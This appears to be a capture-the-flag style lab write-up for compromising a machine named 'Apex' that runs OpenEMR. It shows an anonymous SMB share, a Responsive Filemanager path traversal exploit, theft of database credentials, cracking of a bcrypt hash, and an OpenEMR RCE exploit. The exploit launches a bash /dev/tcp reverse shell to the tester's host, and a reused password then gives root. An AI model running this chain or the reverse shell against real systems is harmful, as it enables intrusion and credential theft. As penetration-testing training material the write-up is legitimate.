## Initial Foothold

Port scan
```
PORT     STATE SERVICE     VERSION
80/tcp   open  http        Apache httpd 2.4.29 ((Ubuntu))
|_http-title: APEX Hospital
| http-methods: 
|_  Supported Methods: HEAD GET POST OPTIONS
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-favicon: Unknown favicon MD5: FED84E16B6CCFE88EE7FFAAE5DFEFD34
445/tcp  open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
3306/tcp open  mysql       MariaDB 5.5.5-10.1.48
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.1.48-MariaDB-0ubuntu0.18.04.1
|   Thread ID: 101
|   Capabilities flags: 63487
|   Some Capabilities: ODBCClient, DontAllowDatabaseTableColumn, LongPassword, Support41Auth, InteractiveClient, Speaks41ProtocolOld, SupportsLoadDataLocal, SupportsCompression, IgnoreSpaceBeforeParenthesis, SupportsTransactions, IgnoreSigpipes, LongColumnFlag, FoundRows, Speaks41ProtocolNew, ConnectWithDatabase, SupportsAuthPlugins, SupportsMultipleResults, SupportsMultipleStatments
|   Status: Autocommit
|   Salt: ]|wch`*O0B;?l$jjXW.|
|_  Auth Plugin Name: mysql_native_password
Service Info: Host: APEX

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: 1h40m00s, deviation: 2h53m14s, median: 0s
| smb2-time: 
|   date: 2026-12-02T06:52:34
|_  start_date: N/A
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.7.6-Ubuntu)
|   Computer name: apex
|   NetBIOS computer name: APEX\x00
|   Domain name: \x00
|   FQDN: apex
|_  System time: 2026-12-02T01:52:33-05:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

```
Ports
-  445 (smb) - login to smb anonymously. Managed to get two files `OpenEMR Success Stories.pdf` and `OpenEMR Features.pdf` under the docs folder.
```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ smbclient //192.168.187.145/docs -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Apr  9 11:47:12 2021
  ..                                  D        0  Fri Apr  9 11:47:12 2021
  OpenEMR Success Stories.pdf         A   290738  Fri Apr  9 11:47:12 2021
  OpenEMR Features.pdf                A   490355  Fri Apr  9 11:47:12 2021

                16446332 blocks of size 1024. 10835640 blocks available
smb: \> mget *
Get file OpenEMR Success Stories.pdf? yes
getting file \OpenEMR Success Stories.pdf of size 290738 as OpenEMR Success Stories.pdf (2406.1 KiloBytes/sec) (average 2406.1 KiloBytes/sec)
Get file OpenEMR Features.pdf? yes
getting file \OpenEMR Features.pdf of size 490355 as OpenEMR Features.pdf (4024.0 KiloBytes/sec) (average 3218.5 KiloBytes/sec)

```
- 3306 (mysql) - Failed to login with default creds
```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ mysql -u root -p -h 192.168.160.145 --skip-ssl
Enter password: 
ERROR 1698 (28000): Access denied for user 'root'@'192.168.45.205'    
```

- 80 (web) - feroxbuster. Found a few suspicious directorys
```
http://192.168.187.145/openemr/
http://192.168.187.145/openemr/admin.php
http://192.168.187.145/filemanager/
http://192.168.187.145/openemr/sites/default/sqlconf.php
```

From `/openemr/admin.php`, we are given the version of openemr used which is 5.0.1 which has RCE on exploitsdb but it requires the login credentials. As we lack those credentials, we continue digging for now

In `/filemanager`, we are greeted by an upload page but we cannot upload php reverse shells. Click the ? icon to find out that it is RESPONSIVE filemanager v.9.13.4 which has a path traversal vulnerability.
```
python3 49359.py http://192.168.160.145 PHPSESSID=89fnp5d4hhsuqeqqiod6gjbe7b /etc/passwd 
```

From exploit, we just follow their use case and substitute our own PHPSESSID. Also, make sure our URL line up with the complete path below
```
url_paste = "%s/filemanager/execute.php?action=paste_clipboard" % (url)
```

```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ python3 49359.py http://192.168.160.145 PHPSESSID=89fnp5d4hhsuqeqqiod6gjbe7b /etc/passwd 
[*] Copy Clipboard
[*] Paste Clipboard
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
lxd:x:105:65534::/var/lib/lxd/:/bin/false
uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin
dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
mysql:x:111:115:MySQL Server,,,:/nonexistent:/bin/false
white:x:1000:1000::/home/white:/bin/sh
```

From AI overview, OpenEMR stores its configuration across a few different files depending on what you are configuring, all located inside your main OpenEMR web root directory (typically `/var/www/html/openemr/` or `/var/www/openemr/` on Linux. 
**Database Configuration (`sqlconf.php`).** Located at `sites/default/sqlconf.php`
**Site-Specific Settings (`config.php`).** Located at `sites/default/config.php`
We try
```
/var/www/openemr/sites/default/sqlconf.php
/var/www/openemr/sites/default/config.php
```

We realised we crashed the file manager perhaps because php files are not allowed there. The files can be found under `http://192.168.160.145/source/`
We see that the files are outside the document folder which coincidentally is only smb share. So we change the line in our exploit to slot into that document folder.
```
# Line 36
url_paste, data="path=Documents", headers=headers)
#Line 41
url_path = "%s/source/Documents/%s" % (url,name_file) #This is the default directory,
```

Launch smb and get those files
```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ smbclient //192.168.160.145/docs -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Dec  2 12:49:28 2026
  ..                                  D        0  Wed Dec  2 12:37:11 2026
  config.php                          N     3318  Wed Dec  2 12:49:28 2026
  sqlconf.php                         N      639  Wed Dec  2 12:49:25 2026
  OpenEMR Success Stories.pdf         A   290738  Fri Apr  9 11:47:12 2021
  OpenEMR Features.pdf                A   490355  Fri Apr  9 11:47:12 2021

                16446332 blocks of size 1024. 10835504 blocks available
smb: \> mget config.php
Get file config.php? yes
getting file \config.php of size 3318 as config.php (66.1 KiloBytes/sec) (average 66.1 KiloBytes/sec)
smb: \> mget sqlconf.php
Get file sqlconf.php? yes
getting file \sqlconf.php of size 639 as sqlconf.php (15.6 KiloBytes/sec) (average 43.4 KiloBytes/sec)
```

In sqlconf.php
```
<?php
//  OpenEMR
//  MySQL Config

$host	= 'localhost';
$port	= '3306';
$login	= 'openemr';
$pass	= 'C78maEQUIEuQ';
$dbase	= 'openemr';

//Added ability to disable
//utf8 encoding - bm 05-2009
global $disable_utf8_flag;
$disable_utf8_flag = false;

$sqlconf = array();
global $sqlconf;
$sqlconf["host"]= $host;
$sqlconf["port"] = $port;
$sqlconf["login"] = $login;
$sqlconf["pass"] = $pass;
$sqlconf["dbase"] = $dbase;
//////////////////////////
//////////////////////////
//////////////////////////
//////DO NOT TOUCH THIS///
$config = 1; /////////////
//////////////////////////
//////////////////////////
//////////////////////////
?>
```

We get sql creds `openemr:C78maEQUIEuQ`. Use openemr and enumerate users
```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ mysql -u openemr -p -h 192.168.160.145 --skip-ssl
Enter password: 
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 46
Server version: 10.1.48-MariaDB-0ubuntu0.18.04.1 Ubuntu 18.04

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openemr            |

MariaDB [(none)]> use openemr
MariaDB [openemr]> select * from users_secure;
+----+----------+--------------------------------------------------------------+--------------------------------+---------------------+-------------------+---------------+-------------------+---------------+
| id | username | password                                                     | salt                           | last_update         | password_history1 | salt_history1 | password_history2 | salt_history2 |
+----+----------+--------------------------------------------------------------+--------------------------------+---------------------+-------------------+---------------+-------------------+---------------+
|  1 | admin    | $2a$05$bJcIfCBjN5Fuh0K9qfoe0eRJqMdM49sWvuSGqv84VMMAkLgkK8XnC | $2a$05$bJcIfCBjN5Fuh0K9qfoe0n$ | 2021-05-17 10:56:27 | NULL              | NULL          | NULL              | NULL          |
+----+----------+--------------------------------------------------------------+--------------------------------+---------------------+-------------------+---------------+-------------------+---------------+
```

Crack hash in john.
```
┌──(kali㉿kali)-[~/offsec/apex]
└─$ john  -w=/usr/share/wordlists/rockyou.txt  hash       
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 32 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
thedoctor        (?)     
1g 0:00:00:10 DONE (2026-12-02 12:58) 0.09124g/s 3977p/s 3977c/s 3977C/s versus..telmo
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```
We get creds `admin:thedoctor` for openemr.

Tried exploit 49486 for RCE. Failed
```
┌──(myenv)─(kali㉿kali)-[~/offsec/apex]
└─$ gem install httpclient docopt
Fetching httpclient-2.11.0.gem
Defaulting to user installation because default installation directory (/var/lib/gems/3.3.0) is not writable.
WARNING:  You don't have /home/kali/.local/share/gem/ruby/3.3.0/bin in your PATH,
          gem executables (httpclient) will not run.
Successfully installed httpclient-2.11.0
Parsing documentation for httpclient-2.11.0
Installing ri documentation for httpclient-2.11.0
Done installing documentation for httpclient after 1 seconds
Fetching docopt-0.6.1.gem
Defaulting to user installation because default installation directory (/var/lib/gems/3.3.0) is not writable.
Successfully installed docopt-0.6.1
Parsing documentation for docopt-0.6.1
Installing ri documentation for docopt-0.6.1
Done installing documentation for docopt after 0 seconds
2 gems installed

┌──(myenv)─(kali㉿kali)-[~/offsec/apex]
└─$ ./49486.rb auto -r http://192.168.160.145/openemr -u admin -p thedoctor -h 192.168.45.205 -t 445
./49486.rb: 13: require: not found
./49486.rb: 14: require: not found
./49486.rb: 16: shell_name: not found
./49486.rb: 17: user: not found
./49486.rb: 18: password: not found
./49486.rb: 19: payload: not found
./49486.rb: 20: lhost: not found
./49486.rb: 21: lport: not found
./49486.rb: 23: doc: not found
```

Try exploit 45161.py. It worked. Caught reverse shell at penelope port 445.
```
┌──(myenv)─(kali㉿kali)-[~/offsec/apex]
└─$ python2 45161.py http://192.168.160.145/openemr -u admin -p thedoctor -c 'bash -i >& /dev/tcp/192.168.45.205/445 0>&1'
 .---.  ,---.  ,---.  .-. .-.,---.          ,---.    
/ .-. ) | .-.\ | .-'  |  \| || .-'  |\    /|| .-.\   
| | |(_)| |-' )| `-.  |   | || `-.  |(\  / || `-'/   
| | | | | |--' | .-'  | |\  || .-'  (_)\/  ||   (    
\ `-' / | |    |  `--.| | |)||  `--.| \  / || |\ \   
 )---'  /(     /( __.'/(  (_)/( __.'| |\/| ||_| \)\  
(_)    (__)   (__)   (__)   (__)    '-'  '-'    (__) 
                                                       
   ={   P R O J E C T    I N S E C U R I T Y   }=    
                                                       
         Twitter : @Insecurity                       
         Site    : insecurity.sh                     

[$] Authenticating with admin:thedoctor
[$] Injecting payload
```


## Privesc
- `sudo -l` - not allowed 
- Check SUID - nothing
- Check capabilities - nothing

Low hanging fruit is trying password that we have previously discovered. Since that was admin password too

```
su root
Password: thedoctor
```

We obtain root shell.
